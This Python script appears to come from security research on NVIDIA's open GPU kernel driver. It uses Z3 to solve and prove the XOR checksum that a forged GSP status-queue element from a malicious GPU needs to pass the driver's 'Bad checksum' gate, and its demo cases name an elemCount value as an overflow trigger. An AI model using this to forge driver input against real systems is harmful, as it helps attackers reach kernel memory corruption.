#!/usr/bin/env python3
"""
Z3 model of the GSP status-queue ALGEBRAIC gate in the NVIDIA open GPU kernel
modules (560.35.03): the _checkSum32 "Bad checksum" gate that a malicious GPU
must satisfy for a forged status-queue element to be accepted by the driver.

Source of truth
---------------
_checkSum32            src/nvidia/inc/kernel/gpu/gsp/message_queue_priv.h:112-123
    NvU64 acc = 0; for each 8-byte LE word in [pData, pData+uLen): acc ^= word;
    return HI32(acc) ^ LO32(acc);
receive gate          src/nvidia/src/kernel/gpu/gsp/message_queue_cpu.c:665-680
    checkSum = _checkSum32(elem, HDR_SIZE + rpc.length);   // non-CC path
    if (checkSum != 0) { "Bad checksum."; continue; }      // <-- the gate

Element layout (GSP_MSG_QUEUE_ELEMENT, message_queue_priv.h:43-51)
    off  0  authTagBuffer[16]
    off 16  aadBuffer[16]
    off 32  checkSum   (NvU32)   <-- the ONLY unknown; attacker solves for it
    off 36  seqNum     (NvU32)
    off 40  elemCount  (NvU32)
    off 48  rpc ...     (HDR_SIZE = 48 = 0x30)
Little-endian x86: the NvU64 word at offset 32 == (seqNum << 32) | checkSum.

The attacker controls every byte of the forged element; only `checkSum` is
unknown. We ask Z3 for the checkSum that makes the gate pass, cross-check it
against a byte-accurate reimplementation, and prove it is the UNIQUE solution.
"""

import struct
from functools import reduce
from z3 import BitVec, BitVecVal, Extract, Solver, sat, unsat, prove, Not

HDR_SIZE = 48  # GSP_MSG_QUEUE_ELEMENT_HDR_SIZE = NV_OFFSETOF(.., rpc)
CKSUM_OFF = 32
SEQNUM_OFF = 36


# ---------- byte-accurate reference implementation of _checkSum32 ----------
def checksum32_ref(buf: bytes) -> int:
    """Exact reimplementation. buf length must be a multiple of 8 (the driver
    zero-pads the element up to the next 8-byte boundary before summing)."""
    assert len(buf) % 8 == 0 and len(buf) > 0
    acc = 0
    for off in range(0, len(buf), 8):
        acc ^= struct.unpack_from("<Q", buf, off)[0]
    return ((acc >> 32) ^ (acc & 0xFFFFFFFF)) & 0xFFFFFFFF


# ---------- build a representative forged element ----------
def forge_element(rpc_len: int, seqnum: int, elemcount: int, payload: bytes) -> bytes:
    """Attacker-chosen bytes; checkSum field left as 0 (placeholder)."""
    span = HDR_SIZE + rpc_len
    span = (span + 7) & ~7                      # round up to 8 (driver zero-pads)
    buf = bytearray(span)
    buf[0:16] = bytes((i * 37 + 5) & 0xFF for i in range(16))   # authTag (arbitrary)
    buf[16:32] = bytes((i * 11 + 2) & 0xFF for i in range(16))  # aad     (arbitrary)
    struct.pack_into("<I", buf, CKSUM_OFF, 0)                   # checkSum placeholder
    struct.pack_into("<I", buf, SEQNUM_OFF, seqnum)
    struct.pack_into("<I", buf, 40, elemcount)
    body = (payload * ((rpc_len // max(len(payload), 1)) + 1))[:rpc_len]
    buf[48:48 + rpc_len] = body
    return bytes(buf)


# ---------- the Z3 model ----------
def solve_checksum(elem: bytes):
    """Return the checkSum NvU32 that makes _checkSum32(elem) == 0, via Z3."""
    nwords = len(elem) // 8
    cksum = BitVec("checkSum", 32)              # the unknown

    words = []
    for w in range(nwords):
        lo = struct.unpack_from("<I", elem, w * 8)[0]
        hi = struct.unpack_from("<I", elem, w * 8 + 4)[0]
        if w * 8 == CKSUM_OFF:                  # word holding checkSum(lo)|seqNum(hi)
            word = _concat_hi_lo(BitVecVal(hi, 32), cksum)   # (seqNum<<32)|checkSum
        else:
            word = BitVecVal((hi << 32) | lo, 64)
        words.append(word)

    acc = reduce(lambda a, b: a ^ b, words)     # XOR all 64-bit words
    fold = Extract(63, 32, acc) ^ Extract(31, 0, acc)   # HI32 ^ LO32

    s = Solver()
    s.add(fold == 0)                            # the "Bad checksum" gate
    assert s.check() == sat, "gate is UNSAT?!"
    val = s.model()[cksum].as_long()

    # uniqueness: is there any OTHER checkSum that also passes?
    s.add(cksum != val)
    unique = s.check() == unsat
    return val, unique, fold, cksum


def _concat_hi_lo(hi32, lo32):
    from z3 import Concat
    return Concat(hi32, lo32)                    # hi in high bits, lo in low bits


# ---------- demo ----------
def main():
    print("== GSP _checkSum32 gate — Z3 solve ==\n")
    cases = [
        # (rpc_len, seqNum, elemCount, payload) — elemCount 0x11 is the overflow trigger
        (0x20, 896, 0x11, b"\x41"),            # round-7 style: fill 0x41, overflow
        (0xFD0, 1121, 0x3E, b"\xbb\x33\x33\x33"),  # round-8 style: big payload, fill 0xbb
        (0x14C, 0, 0x01, bytes(range(256))),   # arbitrary single-element payload
    ]
    for i, (rpc_len, seqnum, elemcount, payload) in enumerate(cases, 1):
        elem = forge_element(rpc_len, seqnum, elemcount, payload)
        val, unique, fold, cksum = solve_checksum(elem)

        # write Z3's answer into the element and run the REAL algorithm on bytes
        chk = bytearray(elem)
        struct.pack_into("<I", chk, CKSUM_OFF, val)
        gate = checksum32_ref(bytes(chk))

        # closed form the harness used: zero the field, checksum == the answer
        zeroed = bytearray(elem)
        struct.pack_into("<I", zeroed, CKSUM_OFF, 0)
        closed_form = checksum32_ref(bytes(zeroed))

        print(f"case {i}: span={len(elem)}B  seqNum={seqnum}  elemCount={elemcount}")
        print(f"   Z3 checkSum      = 0x{val:08x}")
        print(f"   gate _checkSum32 = 0x{gate:08x}   -> {'ACCEPT' if gate==0 else 'REJECT'}")
        print(f"   unique solution  = {unique}")
        print(f"   == closed form (zero-then-sum)? {val == closed_form}\n")

    # Prove the general identity symbolically (not just for sampled payloads):
    # for ANY element bytes, fold==0  <=>  checkSum == H ^ L, i.e. the solution
    # is unique and linear. We prove it over fully symbolic other-words.
    print("== symbolic proof: solution is unique & linear for ALL payloads ==")
    H = BitVec("H", 32)   # XOR of all high32 halves (incl seqNum)
    L = BitVec("L", 32)   # XOR of all low32 halves EXCEPT the checkSum field
    ck = BitVec("ck", 32)
    fold = H ^ (ck ^ L)                      # fold == H ^ S_lo, S_lo = ck ^ L
    prove((fold == 0) == (ck == (H ^ L)))    # gate passes IFF ck == H^L
    print("   proved: _checkSum32 gate  <=>  checkSum == (H ^ L)   [one XOR, no search]")


if __name__ == "__main__":
    main()
